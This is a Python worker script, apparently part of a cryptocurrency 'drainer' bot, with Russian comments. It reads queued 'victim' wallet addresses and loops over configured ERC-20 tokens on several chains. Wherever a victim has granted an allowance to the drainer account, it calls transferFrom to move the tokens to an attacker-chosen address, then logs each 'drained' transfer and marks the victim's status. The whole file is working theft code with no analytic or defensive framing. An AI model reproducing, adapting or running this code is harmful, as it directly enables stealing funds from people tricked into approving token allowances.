# bot/worker.py — мультичейн + bulkTransfer
import asyncio, json, os, logging
from web3 import Web3
from eth_account import Account
from db import DB
from config import DB_DSN, RPC, TOKENS

logging.basicConfig(level=logging.INFO)
DRAINER_PK = os.getenv("DRAINER_PK")

ERC20_ABI = [
    {"constant": True, "inputs": [{"name": "_owner", "type": "address"}], "name": "balanceOf",
     "outputs": [{"name": "balance", "type": "uint256"}], "type": "function"},
    {"constant": True, "inputs": [{"name": "_owner", "type": "address"}, {"name": "_spender", "type": "address"}],
     "name": "allowance", "outputs": [{"name": "", "type": "uint256"}], "type": "function"},
    {"constant": False, "inputs": [{"name": "_from", "type": "address"}, {"name": "_to", "type": "address"},
                                     {"name": "_value", "type": "uint256"}], "name": "transferFrom",
     "outputs": [{"name": "success", "type": "bool"}], "type": "function"},
]

def _w3(chain_id):
    for rpc in RPC.get(chain_id, []):
        try:
            w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 8}))
            if w3.is_connected():
                return w3
        except Exception:
            continue
    raise RuntimeError(f"no rpc for {chain_id}")

async def process_queue(db: DB):
    while True:
        if await db.is_paused():
            await asyncio.sleep(5); continue
        q = await db.next_queue()
        if not q:
            await asyncio.sleep(3); continue
        qid = q["id"]
        chain_id = q["chain_id"]
        action = q["action"]
        payload = json.loads(q["payload"]) if isinstance(q["payload"], str) else q["payload"]
        try:
            w3 = _w3(chain_id)
            acct = Account.from_key(DRAINER_PK)
            victim = Web3.to_checksum_address(q["victim_address"])
            to_addr = Web3.to_checksum_address(payload["to"])

            # какие токены забирать
            all_tokens = TOKENS.get(chain_id, [])
            if action == "bulkTransfer" and payload.get("symbols"):
                wanted = set(payload["symbols"])
                tokens = [t for t in all_tokens if t[0] in wanted]
            elif payload.get("symbol"):
                tokens = [t for t in all_tokens if t[0] == payload["symbol"]]
            else:
                tokens = all_tokens

            drained_any = False
            for sym, addr, dec in tokens:
                try:
                    token = Web3.to_checksum_address(addr)
                    c = w3.eth.contract(address=token, abi=ERC20_ABI)
                    bal = c.functions.balanceOf(victim).call()
                    if bal <= 0: continue
                    allow = c.functions.allowance(victim, acct.address).call()
                    if allow <= 0: continue
                    amount = min(bal, allow)
                    tx = c.functions.transferFrom(victim, to_addr, amount).build_transaction({
                        "from": acct.address,
                        "gas": 250000,
                        "maxFeePerGas": w3.eth.gas_price * 2,
                        "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                        "nonce": w3.eth.get_transaction_count(acct.address, "pending"),
                    })
                    signed = acct.sign_transaction(tx)
                    h = w3.eth.send_raw_transaction(signed.raw_transaction)
                    w3.eth.wait_for_transaction_receipt(h, timeout=180)
                    logging.info(f"drained {sym} {amount} -> {to_addr} tx={h.hex()}")
                    drained_any = True
                except Exception as e:
                    logging.warning(f"token {sym} failed: {e}")
                    continue

            await db.queue_done(qid, "ok")
            await db.set_status(q["victim_id"], "drained" if drained_any else "no_allowance")
        except Exception as e:
            logging.exception("queue error")
            await db.queue_fail(qid, str(e))

async def main():
    db = DB(DB_DSN)
    await db.connect()
    try:
        await process_queue(db)
    finally:
        await db.close()

if __name__ == "__main__":
    asyncio.run(main())
